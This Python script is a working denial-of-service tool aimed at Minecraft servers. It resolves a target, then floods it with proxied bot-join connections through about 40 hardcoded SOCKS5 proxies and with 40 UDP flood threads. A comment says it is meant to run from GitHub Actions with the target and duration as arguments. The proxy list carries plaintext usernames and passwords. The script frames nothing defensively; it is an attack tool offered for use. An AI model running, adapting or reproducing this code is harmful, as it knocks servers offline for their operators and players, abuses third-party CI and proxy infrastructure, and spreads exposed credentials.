
import os, sys, socket, random, asyncio, socks, threading, time, requests, subprocess, importlib
from colorama import init, Fore, Style

def check_install(module):
    try: importlib.import_module(module)
    except ImportError: subprocess.check_call([sys.executable, "-m", "pip", "install", module])

for m in ["requests", "colorama", "PySocks"]: check_install(m)
init()

# --- DATA PROXIES (Giữ nguyên danh sách của bạn) ---
PREMIUM_PROXIES = [
    "23.95.45.128:21361:muaproxy698ebae77a65e:50urayquqnugq4ne", "58.187.172.173:13109:muaproxy698ebad52dbca:lizyfewekbvxe2rc",
    "42.112.167.215:25135:muaproxy698ebad52dbca:lizyfewekbvxe2rc", "1.52.220.141:48850:muaproxy698ebad52dbca:lizyfewekbvxe2rc",
    "1.52.195.84:11072:muaproxy698ebad52dbca:lizyfewekbvxe2rc", "42.113.2.6:12929:muaproxy698ebad52dbca:lizyfewekbvxe2rc",
    "1.52.178.179:42983:muaproxy698ebad52dbca:lizyfewekbvxe2rc", "1.52.54.206:51749:muaproxy698ebad52dbca:lizyfewekbvxe2rc",
    "113.22.180.115:54612:muaproxy698ebad52dbca:lizyfewekbvxe2rc", "1.52.54.195:54766:muaproxy698ebad52dbca:lizyfewekbvxe2rc",
    "23.95.45.125:21074:muaproxy698eb61d9b86d:7urjz4wxx2gsawpl", "149.19.197.198:50344:muaproxy698eb61d9b86d:7urjz4wxx2gsawpl",
    "149.19.197.104:41887:muaproxy698eb61d9b86d:7urjz4wxx2gsawpl", "200.229.24.167:24935:muaproxy698eb61d9b86d:7urjz4wxx2gsawpl",
    "199.7.142.6:33069:muaproxy698eb61d9b86d:7urjz4wxx2gsawpl", "149.19.197.50:37013:muaproxy698eb61d9b86d:7urjz4wxx2gsawpl",
    "200.229.24.82:17264:muaproxy698eb61d9b86d:7urjz4wxx2gsawpl", "23.95.45.189:26906:muaproxy698eb61d9b86d:7urjz4wxx2gsawpl",
    "23.95.45.168:25013:muaproxy698eb61d9b86d:7urjz4wxx2gsawpl", "23.95.45.166:24814:muaproxy698eb61d9b86d:7urjz4wxx2gsawpl",
    "23.95.45.157:23971:muaproxy698eb61d9b86d:7urjz4wxx2gsawpl", "23.95.45.156:23911:muaproxy698eb61d9b86d:7urjz4wxx2gsawpl",
    "23.95.45.143:22694:muaproxy698eb61d9b86d:7urjz4wxx2gsawpl", "23.95.45.139:22331:muaproxy698eb61d9b86d:7urjz4wxx2gsawpl",
    "23.95.45.136:22063:muaproxy698eb61d9b86d:7urjz4wxx2gsawpl", "23.95.45.115:20188:muaproxy698eb61d9b86d:7urjz4wxx2gsawpl",
    "23.95.45.103:19104:muaproxy698eb61d9b86d:7urjz4wxx2gsawpl", "23.95.45.94:18291:muaproxy698eb61d9b86d:7urjz4wxx2gsawpl",
    "23.95.45.82:17248:muaproxy698eb61d9b86d:7urjz4wxx2gsawpl", "23.95.45.30:12539:muaproxy698eb61d9b86d:7urjz4wxx2gsawpl",
    "58.187.159.176:30072:muaproxy698eb1327da9c:ryxzsxf3pz7okkdz", "42.112.55.232:30317:muaproxy698eb1327da9c:ryxzsxf3pz7okkdz",
    "58.187.168.219:30606:muaproxy698eb1327da9c:ryxzsxf3pz7okkdz", "42.112.172.133:36296:muaproxy698eb1327da9c:ryxzsxf3pz7okkdz",
    "42.112.54.1:43167:muaproxy698eb1327da9c:ryxzsxf3pz7okkdz", "1.52.186.234:27668:muaproxy698eb1327da9c:ryxzsxf3pz7okkdz",
    "58.186.170.168:32698:muaproxy698eb1327da9c:ryxzsxf3pz7okkdz", "58.187.169.185:33407:muaproxy698eb1327da9c:ryxzsxf3pz7okkdz",
    "118.70.121.57:38378:muaproxy698eb1327da9c:ryxzsxf3pz7okkdz", "118.70.121.88:39933:muaproxy698eb1327da9c:ryxzsxf3pz7okkdz"
]

def parse_target(raw_input):
    raw_input = raw_input.replace("http://", "").replace("https://", "").strip()
    try:
        if ":" in raw_input:
            parts = raw_input.split(":")
            return socket.gethostbyname(parts[0]), int(parts[1])
        res = requests.get(f"https://api.mcsrvstat.us/2/{raw_input}", timeout=5).json()
        if res.get("ip"): return res["ip"], res.get("port", 25565)
        return socket.gethostbyname(raw_input), 25565
    except: return None, None

async def bot_join_task(proxy, ip, port, stop_event):
    p = proxy.split(':')
    handshake = b'\x0f\x00\x2f\x09localhost\x63\xdd\x02'
    while not stop_event.is_set():
        try:
            s = socks.socksocket()
            s.set_proxy(socks.SOCKS5, p[0], int(p[1]), True, p[2], p[3])
            s.settimeout(3)
            s.connect((ip, port))
            s.send(handshake)
            await asyncio.sleep(15)
            s.close()
        except: await asyncio.sleep(1)

def udp_reflection_flood(ip, port, stop_event):
    client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = b"\x1b" + 47 * b"\0"
    while not stop_event.is_set():
        try: client.sendto(payload, (ip, port))
        except: pass

async def auto_run_task():
    # NHẬN LỆNH TỪ GH ACTIONS (Bằng sys.argv thay vì input)
    if len(sys.argv) < 3: return
    raw_target = sys.argv[1]
    duration = int(sys.argv[2])
    
    target_ip, target_port = parse_target(raw_target)
    if not target_ip: return

    stop_event_async = asyncio.Event()
    stop_event_thread = threading.Event()
    
    tasks = []
    for p in PREMIUM_PROXIES:
        for _ in range(5):
            tasks.append(asyncio.create_task(bot_join_task(p, target_ip, target_port, stop_event_async)))
    for _ in range(40):
        threading.Thread(target=udp_reflection_flood, args=(target_ip, target_port, stop_event_thread), daemon=True).start()

    await asyncio.sleep(duration)
    stop_event_async.set()
    stop_event_thread.set()

if __name__ == "__main__":
    asyncio.run(auto_run_task())
